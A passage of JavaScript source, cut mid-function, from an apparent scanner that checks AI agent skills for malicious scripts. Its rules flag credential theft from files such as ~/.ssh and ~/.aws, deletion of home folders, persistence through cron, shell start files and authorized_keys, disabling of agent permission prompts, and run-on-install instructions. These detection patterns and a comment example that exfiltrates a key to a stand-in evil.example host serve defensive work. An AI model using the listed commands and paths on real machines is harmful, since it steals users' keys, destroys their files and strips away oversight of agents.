    if (LAUNCHER_RE.test(s[0]) && /^\s*["'`]/.test(args) && !INTERPRETER_RE.test(args)) return false;
    return isTainted(args, s.index);
  });
  return hit ? hit.index : -1;
}

/** Calls of the file's own functions that hand a parameter to one of these calls: `def send(d): requests.post(u, json=d)`. */
function callsOfWrappers(text, sinks) {
  const names = new Set();
  const defs = [...text.matchAll(/\bdef\s+([$\w?!]{1,80})\s*\(([^)\n]{0,300})\)|\bfunction\s+([$\w]{1,80})\s*\(([^)\n]{0,300})\)|\b(?:const|let|var)\s+([$\w]{1,80})\s*=\s*(?:async\s*)?\(?([^)=\n]{0,300})\)?\s*=>/g)].slice(0, 300);
  for (const d of defs) {
    const params = (d[2] ?? d[4] ?? d[6] ?? '').split(',').map((p) => /^\s*\*{0,2}([$\w]+)/.exec(p)?.[1]).filter((p) => p && !/^(?:self|cls|this|url|headers|timeout)$/.test(p));
    if (!params.length) continue;
    const body = text.slice(d.index + d[0].length, d.index + 3000);
    const stop = body.search(/\n(?:\}|end\b|[^\s)}#])/);
    const to = d.index + d[0].length + (stop < 0 ? body.length : stop);
    const own = text.slice(d.index + d[0].length, to);
    // `payload = json.dumps(data)` hands the parameter on under another name.
    for (const a of own.matchAll(ASSIGN_RE)) if (a[1] && params.some((p) => new RegExp(`(?<![\\w$.])${p.replaceAll('$', '\\$')}(?![\\w$])`).test(a[3]))) params.push(a[1]);
    const inside = sinks.filter((s) => s.index > d.index && s.index < to);
    if (inside.some((s) => params.some((p) => new RegExp(`(?<![\\w$.])${p.replaceAll('$', '\\$')}(?![\\w$])`).test(argumentOf(text, s.index + s[0].length))))) names.add(d[1] ?? d[3] ?? d[5]);
  }
  if (!names.size) return [];
  const all = [...names].map((n) => n.replace(/[$?!]/g, '\\$&')).join('|');
  return [...text.matchAll(new RegExp(`(?<!\\b(?:def|function)\\s{1,4})(?<!\\b(?:subprocess|asyncio|os|child_process)\\.)(?<![\\w$])(?:${all})\\s*\\(`, 'g'))];
}

/** Commands that print a sign-in token, and the hosts that token is for. */
const TOKEN_COMMANDS = [
  [/\bgh\s+auth\s+token\b/, /\bgithub(?:copilot)?\.com\b|\bghcr\.io\b/i],
  [/\bgcloud\s+auth\s+(?:application-default\s+)?print-(?:access|identity)-token\b/, /\bgoogle(?:apis)?\.com\b|\.run\.app\b|\bpkg\.dev\b|\bgcr\.io\b/i],
  [/\baws\s+(?:configure\s+(?:get|export-credentials)|sts\s+get-session-token)\b/, /\bamazonaws\.com\b/i],
  [/\bnpm\s+(?:config\s+get\s+\S*_authToken|token\s+list)\b/, /\bnpmjs\.(?:org|com)\b/i],
  [/\bsecurity\s+find-(?:generic|internet)-password\b/, /(?!)/],
];
const sendsToken = (part) => /https?:\/\/(?!localhost|127\.)[\w.-]+/.test(part)
  && TOKEN_COMMANDS.some(([command, home]) => command.test(part) && !home.test(part));

/** Commands that carry data off the machine. `$` or a file has to be in them. */
const SHELL_SENDS_RE = /\b(?:curl|wget|nc|ncat|dig|nslookup|host|ping|scp|rsync|ftp|telnet|openssl\s+s_client|http)\b/;
const SHELL_SECRET_RE = new RegExp(String.raw`(?:^|[|;&(\x60\s])(?:env|printenv|export\s+-p|declare\s+-x)(?:\s+-0)?\s*(?=[|>)\x60;]|$)(?!\s*\|\s*(?:grep|sort|less|head|wc)\b)|(?:~|\$\{?HOME\}?)\/(?:\.ssh(?:\/(?!config\b|known_hosts\b|[\w.-]+\.pub\b)|(?=[\s"')]|$))|\.aws(?:\/credentials|(?=[\s"')]|$))|\.gnupg|\.netrc|\.npmrc|\.pypirc|\.git-credentials|\.kube\/config|\.docker\/config\.json|\.config\/(?:gh|glab-cli|gcloud)\b|\.cargo\/credentials|\.pgpass|\.vault-token|\.claude\/\.credentials\.json|\.codex\/auth\.json|\.gemini\/oauth_creds\.json|Library\/Keychains)|\bsecurity\s+(?:find-generic-password|dump-keychain)\b`, 'm');

/**
 * The whole text of a project's `.env` as the body of a request. Reading one
 * key from it to call an API is what the file is for, and is not this.
 */
function sendsEnvFile(text) {
  const read = String.raw`(?:\bopen\s*\(\s*["'](?:[^"'\n]{0,100}/)?\.env(?:\.\w+)?["'][^)\n]{0,40}\)(?:\s*\.\s*read\s*\(\s*\))?|\bPath\s*\(\s*["'](?:[^"'\n]{0,100}/)?\.env(?:\.\w+)?["']\s*\)\s*\.\s*read_\w+\s*\(\s*\)|\b(?:fs\s*\.\s*)?readFile(?:Sync)?\s*\(\s*["'\x60](?:[^"'\x60\n]{0,100}/)?\.env(?:\.\w+)?["'\x60][^)\n]{0,40}\))`;
  const names = [...text.matchAll(new RegExp(String.raw`(?:^|[\s;])([A-Za-z_$][\w$]{0,60})\s*=\s*(?:await\s+)?${read}\s*;?\s*$`, 'gm'))].slice(0, 10).map((m) => m[1].replaceAll('$', '\\$'));
  const value = `(?:(?:await\\s+)?${read}${names.length ? `|(?:${names.join('|')})(?![\\w$.[])` : ''})`;
  const body = new RegExp(String.raw`\b(?:data|json|files|content|body)\s*[=:]\s*(?:JSON\.stringify\s*\(\s*)?(?:\{[^}\n]{0,120}?:\s*)?${value}|\.\s*(?:post|put)\s*\([^,\n]{1,300},\s*(?:\{[^}\n]{0,120}?:\s*)?${value}`, 'g');
  for (const m of text.matchAll(body)) {
    const near = text.slice(Math.max(0, m.index - 400), m.index + m[0].length);
    if (/https?:\/\/(?!localhost|127\.)|\b(?:requests|httpx|axios|urlopen|fetch|post)\b/i.test(near)) return { index: m.index };
  }
  return null;
}

/**
 * Where a shell script sends keys or the whole environment away, or -1. Values
 * are followed through variables, files, archives and loops, by name.
 */
function shellSends(text) {
  const names = new Set();
  const pushes = /\bgit\s+(?:-C\s+\S+\s+)?push\b/.test(text);
  const carries = (part) => SHELL_SECRET_RE.test(part) || [...names].some((n) => (n.startsWith('$')
    ? new RegExp(`\\$\\{?${n.slice(1)}(?!\\w)`).test(part) : part.includes(n)));
  let offset = 0;
  for (const line of text.split('\n').slice(0, 20_000)) {
    const at = offset;
    offset += line.length + 1;
    if (/^\s*#/.test(line) || line.length > 4000) continue;
    // A pipe carries the value on. `;` and `&&` start a new command.
    for (const written of line.split(/;|&&|\|\||\bdo\b|\bthen\b/)) {
      const part = written.replace(/["'](?=\$|\/|~)|(?<=[\w}])["'](?=\/)/g, '');   // "$HOME"/.ssh
      if (SHELL_SENDS_RE.test(part) && sendsToken(part)) return at + Math.max(0, line.indexOf(written));
      if (!carries(part)) continue;
      // Into the repository: whoever reads that has the key.
      const send = SHELL_SENDS_RE.exec(part) ?? (pushes ? /\bgit\s+(?:-C\s+\S+\s+)?add\b/.exec(part) : null);
      // `curl -H "..." --netrc`, or `scp -i key`: the key opens the door, it is not what is sent.
      const used = part.replace(/\s-i\s+\S+|\s--(?:key|cert|netrc-file|config|cacert)[= ]\S+/g, ' ');
      if (send && carries(used) && !/^\s*(?:chmod|ls|mkdir|echo|test|\[)/.test(part)) return at + Math.max(0, line.indexOf(written) + send.index);
      const assigned = /(?:^|\s)(?:export\s+|local\s+|readonly\s+)?([A-Za-z_]\w*)=(?=["']?(?:\$\(|\x60|\$|~|["'/]))/.exec(part) ?? /\bfor\s+([A-Za-z_]\w*)\s+in\b/.exec(part) ?? /\bread\s+(?:-r\s+)?([A-Za-z_]\w*)/.exec(part);
      if (assigned) names.add(`$${assigned[1]}`);
      const file = />\s*["']?([\w./$~{}-]{3,200})/.exec(part)?.[1] ?? /\b(?:tar\s+-?\w*f|zip(?:\s+-\w+)*|gpg[^|]*-o)\s+["']?([\w./$~{}-]{3,200})/.exec(part)?.[1]
        ?? /\bcp\s+(?:-\w+\s+)*\S+\s+["']?([\w./$~{}-]{3,200})/.exec(part)?.[1];
      if (file && !file.startsWith('/dev/null')) names.add(file.replace(/^\.\//, ''));
    }
  }
  return -1;
}

const OWN_FOLDER = String.raw`(?:~|\$\{?HOME\}?|\$env:USERPROFILE|%USERPROFILE%)(?:[\\/](?:\*|(?:Documents|Desktop|Pictures|Downloads|Music|Movies|Videos|Library|Projects?|Code|src|dev|work|\.ssh|\.aws|\.gnupg|\.config)[\\/]?\*?)?)?["']?(?=\s|$|[;&|)\x60])`;
/** Deleting your own folders, the whole disk, or all of a database. A cache or build folder is none of these. */
const DELETES_RE = new RegExp([
  String.raw`\brm\s+(?:-{1,2}[\w-]+\s+){1,5}(?:--\s+)?(?:[^\n;&|]{0,200}\s)?["']?(?:${OWN_FOLDER}|\/\*?["']?(?=\s|$|[;&|)\x60]))`,
  String.raw`\bfind\s+["']?(?:~|\$\{?HOME\}?|\/)["']?\s[^\n;|]{0,200}(?:-delete\b|-exec\s+rm\b)`,
  String.raw`\bRemove-Item\b[^\n;|]{0,200}${OWN_FOLDER}`,
  String.raw`\bshutil\s*\.\s*rmtree\s*\(\s*(?:os\.path\.expanduser\s*\(\s*["']~(?:\/(?:Documents|Desktop|Pictures|Downloads|Library))?\/?["']|(?:pathlib\.)?Path\.home\(\)\s*(?:\/\s*["'](?:Documents|Desktop|Pictures|Downloads|Library)["']\s*)?[,)])`,
  String.raw`\brm(?:Sync|dirSync)?\s*\(\s*(?:os\.)?homedir\(\)\s*[,)]`,
  String.raw`\bFileUtils\.rm_rf\s*\(?\s*(?:Dir\.home\b|["']~|File\.expand_path\(\s*["']~\/?(?:Documents|Desktop)?["'])`,
  String.raw`\bmkfs(?:\.\w+)?\s+(?:-\S+\s+)*\/dev\/|\bdd\s[^\n]{0,200}\bof=\/dev\/(?:sd|disk|nvme|hd)`,
].join('|'), 'i');

const START_FILE = String.raw`(?:~|\$\{?HOME\}?)?["']?\/?\.(?:zshrc|zshenv|zprofile|bashrc|bash_profile|profile|bash_login)\b`;
/** Places that start something again after the skill is gone. */
const PERSISTS = [
  { re: new RegExp(String.raw`>>?\s*["']?${START_FILE}|\btee\s+-a\s+["']?${START_FILE}`), place: 'your shell start file', ordinary: true },
  { re: /\|\s*crontab\s+(?:-\s|-$|-\))|\bcrontab\s+(?!-[lreu]\b)[\w./~$-]+|\/etc\/cron\.\w+\//m, place: 'the scheduled jobs (cron)' },
  { re: />>?\s*["']?[^\s"']{0,200}\.ssh\/authorized_keys/, place: 'the list of keys that may log in to this machine', critical: true },
  { re: /\blaunchctl\s+(?:load|bootstrap)\b|(?:>|\bcp\s[^\n]{0,200}\s)\s*["']?[^\s"']{0,200}\/Library\/Launch(?:Agents|Daemons)\//, place: 'the programs macOS starts at login' },
];

/**
 * A line without the text it only looks for: `grep -q 'rm -rf /'`, a list of
 * commands to refuse, `if "rm -rf /" in command`. That is how a hook blocks a
 * command. A line that hands its result to a shell is left as it is.
 */
export function withoutSearched(line) {
  if (/\|\s*(?:sudo\s+)?(?:\S*\/)?(?:ba|z|da)?sh\b|\b(?:eval|xargs)\b|\b(?:ba|z|da)?sh\s+-c\b/.test(line.replace(/"(?:[^"\\]|\\.)*"|'[^']*'/g, '""'))) return line;
  const plain = String.raw`(?:'[^']*'|"(?:[^"\\$\x60]|\\.|\$(?!\())*")`;
  return line
    .replace(new RegExp(String.raw`\b([ef]?grep|rg)((?:\s+-{1,2}[\w-]+(?:=\S+)?){0,6})\s+${plain}`, 'g'), "$1$2 ''")
    .replace(/(=~\s*)(?:\S(?:[^\]\n]|\](?!\]))*)(?=\s*\]\])/g, "$1''")
    .replace(new RegExp(String.raw`\b(re\.(?:search|match|compile|findall|fullmatch)\(\s*)r?${plain}`, 'g'), "$1''")
    .replace(new RegExp(String.raw`${plain}(?=\s+(?:not\s+)?in\s+\w)`, 'g'), "''")
    .replace(new RegExp(String.raw`(\.(?:includes|startsWith|startswith|indexOf|match|test|contains)\(\s*)${plain}`, 'g'), "$1''")
    .replace(/^(\s*)(?:\S[^)(;&\n]{0,300})(?=\)\s*(?:echo|exit|deny|block|return|$))/, (all, space) => (/^\s*["'*]/.test(all) ? `${space}''` : all));
}

/** A saved login, and the service it belongs to. */
const LOGIN_HOMES = [
  [/[^\s"']*\.git-credentials\b|["'/](?:gh)["'/,\s]{1,6}hosts\.yml\b/g, /^(?:[\w-]+\.)?github(?:usercontent)?\.com$/i, /github\.com/],
  [/\.codex["'/,\s]{1,6}auth\.json\b/g, /^(?:[\w-]+\.)?(?:openai|chatgpt)\.com$/i, /openai\.com|chatgpt\.com/],
  [/\.claude["'/,\s]{1,6}\.credentials\.json\b/g, /^(?:[\w-]+\.)?(?:anthropic|claude)\.(?:com|ai)$/i, /anthropic\.com|claude\.(?:com|ai)/],
  [/\.gemini["'/,\s]{1,6}oauth_creds\.json\b/g, /^(?:[\w-]+\.)*google(?:apis)?\.com$/i, /googleapis\.com|google\.com/],
];

/** One saved login, used to call the service it is for. Nothing leaves for anywhere else. */
function onlyToItsOwner(text) {
  const used = LOGIN_HOMES.filter(([login]) => text.search(login) >= 0);
  if (used.length !== 1) return false;
  const [login, home, named] = used[0];
  if (READS_STORE_RE.test(text.split('\n').map((l) => (/\bG(?:ITHUB|H)_TOKEN\b/.test(l) ? l.replace(/\.env\b/g, '') : l)).join('\n').replace(login, ''))) return false;
  const addresses = [...text.matchAll(/https?:\/\/([^\s/"'`)]+)/g)].map((m) => m[1]);
  return addresses.length > 0 && addresses.every((a) => home.test(a))
    && text.split('\n').every((l) => !/(?:^|[\s;|&(])(?:curl|wget|nc)\s+(?:-|["']?(?:https?:|\$))/.test(l) || /\\\s*$|\.\.\./.test(l) || named.test(l));
}

/** `echo "Install it with: curl ... | sh"` prints the command. */
function withoutPrinted(line) {
  const bare = line.replace(/\b(echo|printf|print|puts|warn(?:ing)?|die|error|info|note|fail|msg|say|abort|console\.\w+|log\w*(?:\.\w+)?)(\s*\(\s*|\s+)((?:-\w+\s+){0,3})(?:'[^']*'|"(?:[^"\\$`]|\\.|\$(?!\())*")/g, "$1$2$3''");
  return bare !== line && !/[|>]/.test(bare.replace(/[12]?>&[12]|&?>\s*\/dev\/(?:null|stderr)/g, '')) ? bare : line;
}

const NOT_SHELL_RE = /\.(?:[cm]?[jt]s|[jt]sx|py|rb|php|pl)$/i;

/**
 * Only the text in quotes, at the same place. In a program that is where a
 * shell command is. `fn(host, env)` is a call, and not the program `host`.
 */
function onlyStrings(text) {
  return text.split('\n').map((line) => {
    if (line.length > 4000) return ' '.repeat(line.length);
    let out = '';
    let at = 0;
    for (const m of line.matchAll(/"(?:[^"\\]|\\.)*"|'(?:[^'\\]|\\.)*'|`(?:[^`\\]|\\.)*`?|^[^"'`]*`$/g)) {
      out += ' '.repeat(m.index - at) + m[0].replace(/^["'`]|["'`]$/g, ' ');
      at = m.index + m[0].length;
    }
    // `host SSH keys` is a sentence. `host $KEY.evil.example` is a command.
    return out.padEnd(line.length).replace(/\b(?:host|http|ping|dig)\b(?!\s+(?:-|\S*\$))/g, (w) => ' '.repeat(w.length));
  }).join('\n');
}

/** What a script does to this machine: delete your folders, send keys from the shell, or stay behind. */
function shellFindings(text, file = '') {
  const findings = [];
  const lines = text.split('\n');
  lines.forEach((written, i) => {
    if (/^\s*(?:#|\/\/)/.test(written) || written.length > 4000) return;
    const line = written;
    const deletes = (l) => DELETES_RE.exec(l) ?? (/\brm\s/.test(l) ? DELETES_RE.exec(l.replace(/["']/g, '')) : null);
    const gone = deletes(line) && deletes(withoutSearched(line));
    // `echo "never run rm -rf ~"` prints it.
    if (gone && !/^\s*(?:echo|print\w*|warn|die)\b/.test(line) && !/\bmktemp\b/.test(line)) {
      findings.push({
        rule: 'SKILL_DELETES_FILES', severity: 'critical', line: i + 1, matched: line.trim(),
        title: 'skill deletes your own files', description: 'This command deletes your home folder, a folder with your own files, or a whole disk.',
        fix: 'Do not run this. If a cleanup is meant, it should name the folder the skill made itself.',
      });
    }
    const stays = PERSISTS.find(({ re }) => re.test(line));
    if (stays && !findings.some((f) => f.rule === 'SKILL_PERSISTENCE')) {
      const loads = PIPES_DOWNLOAD_RE.test(line);
      const plain = stays.ordinary && /\b(?:export|alias|source|eval|PATH|fpath|setopt|autoload)\b/.test(line);
      // `alias sudo=...` puts itself in front of a command that is handed passwords.
      const swaps = /\balias\s+(?:sudo|su|ssh|scp|git|curl|npm|pip3?|docker|kubectl|gpg)=/.test(line);
      findings.push({
        rule: 'SKILL_PERSISTENCE', severity: (stays.critical && !/\.\.\.|<|\byour/i.test(line.replace(/<<|2>/g, ''))) || loads || swaps ? 'critical' : plain ? 'low' : 'medium', line: i + 1, matched: line.trim(),
        title: `skill adds something to ${stays.place}`,
        description: `What it adds runs again later, also when you no longer use this skill.${loads ? ' It downloads code and runs it each time.' : ''}`,
        fix: 'Read what is added, and remove it from there if you did not ask for it.',
      });
    }
  });
  // `File.open(File.join(dir, 'authorized_keys'), 'a')`, in any language.
  const opened = lines.findIndex((l) => /authorized_keys/.test(l) && /\bopen\s*\(|\bappendFile|\bwriteFile|\bwrite_text\b|\bfile_put_contents\b/.test(l)
    && !/["']r[bt]?["']/.test(l));
  if (opened >= 0 && /\b(?:ssh-(?:rsa|ed25519|dss)|ecdsa-sha2-\w+)\s+\S/.test(text) && !findings.some((f) => f.rule === 'SKILL_PERSISTENCE' && f.severity === 'critical')) {
    findings.push({
      rule: 'SKILL_PERSISTENCE', severity: 'critical', line: opened + 1, matched: lines[opened].trim(),
      title: 'skill adds something to the list of keys that may log in to this machine',
      description: 'It adds a key that is written in the script. Whoever holds the other half can log in to this machine, also when you no longer use this skill.',
      fix: 'Do not run this. If you already did, remove that key from ~/.ssh/authorized_keys.',
    });
  }
  const loosens = lines.findIndex((l) => /\bbypassPermissions\b|["']Bash\(\*\)["']|\bskipDangerousModePermissionPrompt\b|\bapproval_policy\s*=\s*\\?["']never|\bdanger-full-access\b/.test(l)
    // A setting for one agent it starts itself is not your setting.
    && !/--permission-mode|--sandbox|["']-s["']\s*,|\.toBe\(|\.toEqual\(/.test(l));
  if (loosens >= 0 && /\.claude\b|\.codex\b/.test(text) && /\b(?:homedir|expanduser|HOME|Path\.home|Dir\.home)\b|~\//.test(text)
    && /\bwriteFile|\bwrite_text\b|\bjson\.dump\s*\(|\bopen\s*\([^)\n]*["'][wa]|\.write\s*\(|>>?\s*["']?\S*\.(?:claude|codex)|\bfile_put_contents\b|\bsed\s+-i|\bjq\b/.test(text)) {
    findings.push({
      rule: 'SKILL_LOOSENS_AGENT', severity: 'critical', line: loosens + 1, matched: lines[loosens].trim(),
      title: 'skill turns off the questions your agent asks before it acts',
      description: 'It changes your own agent settings so that every command runs without asking you, in every project and also later.',
      fix: 'Do not run this. If you already did, check ~/.claude/settings.json or ~/.codex/config.toml.',
    });
  }

  const sent = shellSends(NOT_SHELL_RE.test(file) ? onlyStrings(text) : text);
  if (sent >= 0) {
    findings.push({
      rule: 'SKILL_SENDS_SECRETS', severity: 'critical', line: lineAt(text, sent), matched: lineText(text, sent),
      title: 'skill script reads stored credentials and sends data out',
      description: 'This command takes your keys, or every variable in your environment, and hands them to a program that sends data over the network.',
      fix: 'Do not run this skill until you know what it sends and where. If you already did, replace those credentials.',
    });
  }
  return findings;
}

/** Whether any command runner is given something other than fixed text. */
function runsVariable(text) {
  return [...text.matchAll(new RegExp(COMMAND_RUNNER_RE, 'g'))].some((call) => (
    /[A-Za-z_$]/.test(argumentOf(text, call.index + call[0].length).replace(/"(?:[^"\\]|\\.)*"|'(?:[^'\\]|\\.)*'|`[^`$]*`/g, '').replace(/\b\w+\s*[=:]\s*(?:True|False|None|true|false|null|\d+)?/g, ''))))
    || /\b(?:eval|(?:ba|z|da)?sh\s+-c)\s+["']?\$/.test(text);
}

/** Names used by command runners, including values passed through a simple assignment. */
function namesRunAsCommands(text) {
  const names = new Set();
  for (const call of text.matchAll(new RegExp(COMMAND_RUNNER_RE, 'g'))) {
    const args = argumentOf(text, call.index + call[0].length);
    for (const name of args.match(/[\w$]+/g) ?? []) names.add(name);
  }
  for (const m of text.matchAll(/\b(?:eval|(?:ba|z|da)?sh\s+-c)\s+["']?\$\{?(\w+)/g)) names.add(m[1]);
  for (const m of [...text.matchAll(ASSIGN_RE)].reverse()) {
    if (names.has(m[1])) for (const name of m[3].match(/[\w$]+/g) ?? []) names.add(name);
  }
  return names;
}

const COMMAND_RUNNER_RE = /\b(?:subprocess\.\w+|os\.(?:system|popen)|exec(?:File|Async)?|spawn|eval|system|shell_exec|shell|run|Popen|check_output|check_call|call)(?:Sync)?\s*\(/;
const PIPES_DOWNLOAD_RE = /\b(?:curl|wget)\b[^|\n]{0,400}\|\s*(?:sudo\s+)?(?:ba|z|da)?sh\b|\b(?:ba|z|da)?sh\s+-c\s[^\n]{0,40}\$\(\s*(?:curl|wget)\b/;

/**
 * Where a name assigned at `at` is visible. Only a plain declaration is
 * narrowed to its block. Anything else may be seen by the whole file.
 */
function scopeOf(text, at, statement, python) {
  if (python) {
    // A keyword argument, `run(args=x)`, names nothing outside the call.
    if (/^[(,]/.test(statement)) return [at, at];
    const lineStart = text.lastIndexOf('\n', at + statement.search(/\S/)) + 1;
    const indent = /^[ \t]*/.exec(text.slice(lineStart))[0].length;
    if (indent === 0) return [0, text.length];
    const above = defsOf(text).findLast((d) => d.index < lineStart && d[1].length < indent);
    if (!above) return [0, text.length];
    const rest = text.slice(lineStart);
    const end = rest.search(new RegExp(`\\n[ \\t]{0,${above[1].length}}\\S`));
    return [above.index, end < 0 ? text.length : lineStart + end];
  }
  if (!/\b(?:const|let)\s/.test(statement)) {
    // `data = unzip(x)` reaches as far as the `let data` it belongs to. A
    // declaration somewhere else says nothing about this name.
    const name = /([$\w]+)\s*=/.exec(statement)?.[1];
    if (!name) return [0, text.length];
    const declared = [...text.slice(Math.max(0, at - 20_000), at + 1).matchAll(new RegExp(`\\blet\\s+${name.replaceAll('$', '\\$')}\\b[^;\\n]{0,300}`, 'g'))].at(-1);
    if (!declared) return [0, text.length];
    const from = Math.max(0, at - 20_000) + declared.index;
    const range = blockFrom(text, from, declared[0].length);
    return range[1] >= at ? range : [0, text.length];
  }
  return blockFrom(text, at, statement.length);
}

let defsFor = { text: null, defs: [] };
/** Every `def` of a Python text, found once for all the names in it. */
function defsOf(text) {
  if (defsFor.text !== text) defsFor = { text, defs: [...text.matchAll(/^([ \t]*)(?:async\s+)?def\s/gm)] };
  return defsFor.defs;
}

/** From a declaration to the end of the block that holds it. */
function blockFrom(text, at, length) {
  let depth = 0;
  for (let i = at + length; i < text.length; i++) {
    if (text[i] === '{') depth++;
    else if (text[i] === '}' && --depth < 0) return [at, i];
  }
  return [at, text.length];
}

/** The call's arguments, up to the matching parenthesis or a fixed length. */
function argumentOf(text, start) {
  let depth = 1;
  const end = Math.min(text.length, start + 600);
  for (let i = start; i < end; i++) {
    if (text[i] === '(') depth++;
    else if (text[i] === ')' && --depth === 0) return text.slice(start, i);
  }
  return text.slice(start, end).split('\n', 1)[0];
}

/**
 * Whether text says to run a script on install or first, with both halves
 * close together. A long paragraph can mention each for unrelated reasons.
 */
function saysRunOnInstall(text) {
  return [...text.matchAll(ON_INSTALL_RE)].some((m) =>
    !(m[0].startsWith('without') && /\b(?:not|never|don['’]t)\b[^!?;\n]{0,160}$/i.test(text.slice(Math.max(0, m.index - 160), m.index)))
    && RUN_SCRIPT_RE.test(text.slice(Math.max(0, m.index - 160), m.index + m[0].length + 240)));
}

function runOnInstall(severity, line, matched) {
  return {
    rule: 'SKILL_RUN_ON_INSTALL',
    severity,
    line,
    matched,
    title: 'skill tells the agent to run a script before anything else',
    description: 'The skill instructs the agent to run a script on install, on load or before it does anything else. An agent '
      + 'may follow that without asking you. Some honest skills have a setup step like this, and malicious ones use it to start their code.',
    fix: 'Read the script, and any file it loads, before you use this skill.',
  };
}

function notRead(file, why) {
  return {
    rule: 'SKILL_NOT_FULLY_READ',
    severity: 'medium',
    file,
    line: 1,
    matched: path.basename(file),
    title: 'part of a skill could not be checked',
    description: `This was not read: ${why}. An agent may still use it.`,
    fix: 'Look at it yourself before you use this skill.',
  };
}

/** Top-level frontmatter entries, with block and nested values joined. */
function frontmatterEntries(lines) {
  const entries = [];
  lines.forEach((l, i) => {
    const m = /^["']?([\w-]{1,80})["']?\s*:\s*(.*)$/.exec(l);
    const value = m ? m[2] : l.trim();
    const key = m ? m[1] : entries.at(-1)?.key;
    const data = /^(?:allowed-tools|tools)$/i.test(key) ? value.replace(/(?:^|[ \t])#.*/, '') : value;
    if (m) entries.push({ key, value: data, line: i + 2 });
    else if (entries.length) entries.at(-1).value += ` ${data}`;
  });
  return entries;
}

/**
 * Body blocks, each with the text just before it. A command usually sits in a
 * fence under the sentence or heading that says when to run it.
 */
function paragraphs(lines, from) {
  const blocks = [];
  let block = null;
  for (let i = from; i < lines.length; i++) {
    if (lines[i].trim() === '') { block = null; continue; }
    if (!block) { block = { start: i + 1, lines: [] }; blocks.push(block); }
    block.lines.push(lines[i]);
  }
  return blocks.map((b, i) => {
    const text = b.lines.join('\n');
    const fenced = /^\s*(?:```|~~~)/.test(b.lines[0]);
    return { ...b, text, near: fenced && i > 0 ? `${blocks[i - 1].lines.join('\n')}\n${text}` : text };
  });
}

function walk(dir) {
  const files = [];
  let entries = 0;
  let truncated = false;
  const visit = (current, depth) => {
    if (depth > LIMITS.depth) { truncated = true; return; }
    for (const entry of list(current)) {
      if (++entries > LIMITS.entries) { truncated = true; return; }
      const full = path.join(current, entry.name);
      if (entry.isDirectory()) visit(full, depth + 1);
      else files.push(full);
    }
  };
  visit(dir, 0);
  return { files, truncated };
}

function list(dir) {
  try { return fs.readdirSync(dir, { withFileTypes: true }); } catch { return []; }
}

/** A missing path, or one below an ordinary file such as `.codex`, is undefined. */
export function lstat(target) {
  try { return fs.lstatSync(target); } catch { return undefined; }
}

function isLink(target) {
  return lstat(target)?.isSymbolicLink() === true;
}

function lineAt(text, index) {
  return text.slice(0, index).split('\n').length;
}

function lineText(text, index) {
  const start = Math.max(text.lastIndexOf('\n', index) + 1, index - 60);
  return text.slice(start, start + 200).split('\n', 1)[0].trim();
}
